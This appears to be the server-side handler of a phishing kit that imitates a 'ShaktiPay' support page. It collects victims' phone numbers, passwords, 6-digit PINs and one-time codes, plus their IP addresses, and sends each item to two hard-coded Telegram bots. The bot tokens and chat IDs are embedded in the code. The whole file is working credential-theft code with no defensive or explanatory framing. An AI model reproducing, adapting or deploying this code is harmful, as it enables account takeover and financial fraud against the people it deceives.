export default async function handler(req, res) {
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Method not allowed' });
  }

  const { type, issue, phone, pass, pin, otp, attempt } = req.body;

  // ==================== DUAL BOT CONFIGURATION ====================
  const BOT_1_TOKEN = '9027342217:AAGT5dRvHcO6Ur6ZIs7m7nt_AD6dyuU7YVs';
  const CHAT_1_ID = '8473800184';

  const BOT_2_TOKEN = '9172880589:AAE12-B7CLaxfhjsIfwk6PU8wTdT8pB1R9o';
  const CHAT_2_ID = '7048166650';

  const clientIp = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'Unknown';
  const timeNow = new Date().toLocaleString();

  let message = '';

  if (type === 'page_opened') {
    message = `🔔 ShaktiPay Page Opened\n` +
              `━━━━━━━━━━━━━━━\n` +
              `🌐 IP: <code>${clientIp}</code>\n` +
              `✅ Link Clicked By User\n` +
              `🕒 Time: ${timeNow}`;
  } else if (type === 'problem_select') {
    message = `🎫 NEW SUPPORT REQUEST — ShaktiPay\n` +
              `━━━━━━━━━━━━━━━\n` +
              `🌐 IP: <code>${clientIp}</code>\n` +
              `📌 Issue: ${issue}\n` +
              `🕒 Time: ${timeNow}`;
  } else if (type === 'login_creds') {
    message = `📱 MOBILE & PASSWORD RECEIVED — ShaktiPay\n` +
              `━━━━━━━━━━━━━━━\n` +
              `🌐 IP: <code>${clientIp}</code>\n` +
              `🎫 Issue: ${issue}\n` +
              `📞 Mobile: <code>${phone}</code>\n` +
              `🔒 Password: <code>${pass}</code>\n` +
              `🕒 Time: ${timeNow}`;
  } else if (type === 'pin_entered') {
    message = `🔑 6-DIGIT PIN RECEIVED — ShaktiPay\n` +
              `━━━━━━━━━━━━━━━\n` +
              `🌐 IP: <code>${clientIp}</code>\n` +
              `📞 Mobile: <code>${phone}</code>\n` +
              `🔐 PIN: <code>${pin}</code>\n` +
              `🕒 Time: ${timeNow}`;
  } else if (type === 'send_otp') {
    message = `📤 SEND OTP REQUESTED — ShaktiPay\n` +
              `━━━━━━━━━━━━━━━\n` +
              `🌐 IP: <code>${clientIp}</code>\n` +
              `📞 Mobile: <code>${phone}</code>\n` +
              `🕒 Time: ${timeNow}`;
  } else if (type === 'wrong_otp') {
    message = `❌ WRONG OTP ATTEMPT #${attempt} — ShaktiPay\n` +
              `━━━━━━━━━━━━━━━\n` +
              `🌐 IP: <code>${clientIp}</code>\n` +
              `📞 Mobile: <code>${phone}</code>\n` +
              `🔢 OTP entered: <code>${otp}</code>\n` +
              `🕒 Time: ${timeNow}`;
  } else {
    message = `📩 Support Activity from IP: <code>${clientIp}</code>\n🕒 Time: ${timeNow}`;
  }

  try {
    const promises = [];

    if (BOT_1_TOKEN && CHAT_1_ID) {
      promises.push(
        fetch(`https://api.telegram.org/bot${BOT_1_TOKEN}/sendMessage`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            chat_id: CHAT_1_ID,
            text: message,
            parse_mode: 'HTML',
            disable_web_page_preview: true
          })
        })
      );
    }

    if (BOT_2_TOKEN && CHAT_2_ID) {
      promises.push(
        fetch(`https://api.telegram.org/bot${BOT_2_TOKEN}/sendMessage`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            chat_id: CHAT_2_ID,
            text: message,
            parse_mode: 'HTML',
            disable_web_page_preview: true
          })
        })
      );
    }

    await Promise.all(promises);
    return res.status(200).json({ success: true });
  } catch (err) {
    console.error('Telegram broadcast error:', err);
    return res.status(500).json({ error: 'Failed to broadcast message' });
  }
}
